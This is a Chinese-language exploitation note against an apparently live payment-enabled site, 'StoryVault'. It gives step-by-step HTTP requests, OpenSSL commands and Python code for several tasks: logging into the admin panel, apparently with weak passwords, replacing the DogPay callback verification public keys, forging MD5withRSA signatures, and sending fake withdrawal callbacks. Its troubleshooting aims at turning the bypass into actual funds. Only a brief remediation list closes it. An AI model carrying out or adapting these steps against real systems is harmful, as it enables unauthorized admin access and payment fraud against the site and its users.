# StoryVault 回调验签公钥可替换 + RSA-MD5 签名伪造（利用笔记）

## 结论
后台财务配置接口 `/backs/finance/saveConfig` 把两把平台回调验签公钥
`dogpay_chain_public_key` / `dogpay_chain_withdraw_public_key` 当作普通可写字段，
替换为攻击者自控 RSA 公钥后，`/api/dogpay/withdrawCallback` 与 `/api/dogpay/rechargeCallback`
的验签即被完全绕过（HTTP 200 + `{"code":0,"msg":"ok"}`）。
验签层成立；本次未观测到业务层副作用（提现单 status 未推进、dogpay_hash 未写入）。

## 成因
DogPay 旧版 SDK 契约（Java `DogPayWallet.dataSignVerify`）：

    RSAUtil.verifyMd5(platformPubKey, RSAUtil.composeParams(params), params.get("sign"))

- `composeParams`：把所有参数按 ASCII 升序拼成 `k1=v1&k2=v2...`，排除 `sign` / `signature`
- 算法：MD5withRSA（PKCS#1 v1.5）+ Base64
- 平台公钥来自后台配置且可被后台接口改写 → 验签信任根被攻击者接管

两个缺陷叠加：**信任根可写** + **签名串完全由请求体决定（无服务端侧随机/密文）**。

## 前置条件
1. 能访问目标站点 443；DNS 解析异常时用 `--resolve <域名>:443:<源站IP>` 且 `--noproxy '*'`
2. 一个后台会话（同类目标优先试弱口令，参见 KB `storyvault-管理后台-thinkphp-登录接口-backs-login-dologin-弱口令-admin`）
3. 自控 RSA 2048 密钥对
4. 一条 `status=0` 的提现单，用于取 SafeCheckCode / 金额 / 收款地址
   `GET /backs/finance/withdraws?_json=1`

## 步骤

### 1. 取得后台会话
```
POST /backs/login/doLogin HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded

username=<admin>&password=<REDACTED>
```
→ `200 {"code":200,"msg":"登录成功"}`，保存 `PHPSESSID`

### 2. 生成自控密钥对
```bash
openssl genrsa -out self_priv.pem 2048
openssl rsa -in self_priv.pem -pubout -outform DER | base64 -w0   # 392 字节 SPKI base64
```

### 3. 替换平台验签公钥（两把都要替换）
```
POST /backs/finance/saveConfig HTTP/1.1
Host: <TARGET>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<...>

<配置页原有全字段，保持顺序>
dogpay_chain_public_key=<自控公钥base64>
dogpay_chain_withdraw_public_key=<自控公钥base64>
<其余敏感项留空 = 不修改>
```
→ `{"code":200,"msg":"提现配置已保存"}`

> `saveConfig` 是**全量表单提交**。先 GET 配置页/`_json=1` 抄全字段再替换，
> 漏字段会把其它支付配置清空，可能直接打断站点业务。

回读校验：
```
GET /backs/finance/config?_json=1
```
→ 公钥原文不回显（值为空），但 `dogpay_chain_public_key_set=1`、
`dogpay_chain_withdraw_public_key_set=1`。**只看 `*_set`，不要被空值误导。**

### 4. 造签名
```python
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
import base64, json

params = {k: str(v) for k, v in body.items() if k not in ("sign", "signature")}
msg = "&".join(f"{k}={params[k]}" for k in sorted(params))   # ASCII 升序
key = serialization.load_pem_private_key(open("self_priv.pem", "rb").read(), None)
sig = base64.b64encode(
    key.sign(msg.encode(), padding.PKCS1v15(), hashes.MD5())
).decode()
body["sign"] = sig
```

### 5. 伪造提现回调
```
POST /api/dogpay/withdrawCallback HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"SafeCheckCode":"<提现单号>","Status":"success","Txid":"<64个a>",
 "Amount":"<单金额>","AddressTo":"<原收款地址>","sign":"<base64 RSA-MD5>"}
```
→ `200 {"code":0,"msg":"ok","data":null}`  = **验签被绕过**

### 6. 业务侧核对
```
GET /backs/finance/withdraws?_json=1
```
本例该单仍 `status=0`、`dogpay_hash=null`、`update_time` 不变
→ 验签层已过，业务层字段口径未对上（未构成资金成果）。

## 阴性对照（必须做）
| 变体 | 期望响应 |
|---|---|
| 空 body | `{"code":1,"msg":"signature failed"}` |
| 有 body 无 sign | `signature failed` |
| sign 改用 RSA-SHA256 | `signature failed` |
| 换钥前的原始请求 | `signature failed` |

若换钥后仍恒定 signature failed，或 SHA256 也能通过 → 本结论不成立，重新审验签实现。

## 常见失败原因
- 漏传 saveConfig 其它字段 → 配置被清空/保存失败，看回读 `*_set`
- 签名串排序不是 ASCII 升序，或忘了排除 `sign`/`signature`
- 值是数字而拼串时用了 `1.2` vs `1.200000` 等精度差异（签名原文必须与请求体字面完全一致）
- Content-Type 与参数位置不一致（JSON 顶层 vs 表单字段）
- 过了验签但业务不生效：需按 SDK 契约逐字段对齐
  `status/type/hash/confirm/createdtime/from/to/amount/chainid/tokenid/tokenaddress/safecode/timestamp`

## 修复建议
1. 验签公钥只读，不提供任何后台写入接口；怀疑泄露立即换回官方公钥
2. 回调校验订单存在性 + 金额/地址/币种逐字段比对，状态机与幂等键
3. 限制 DogPay 出口 IP，启用 `chain_withdraw_public_key` 双向签名
4. 财务配置接口加审计、二次确认与最小权限
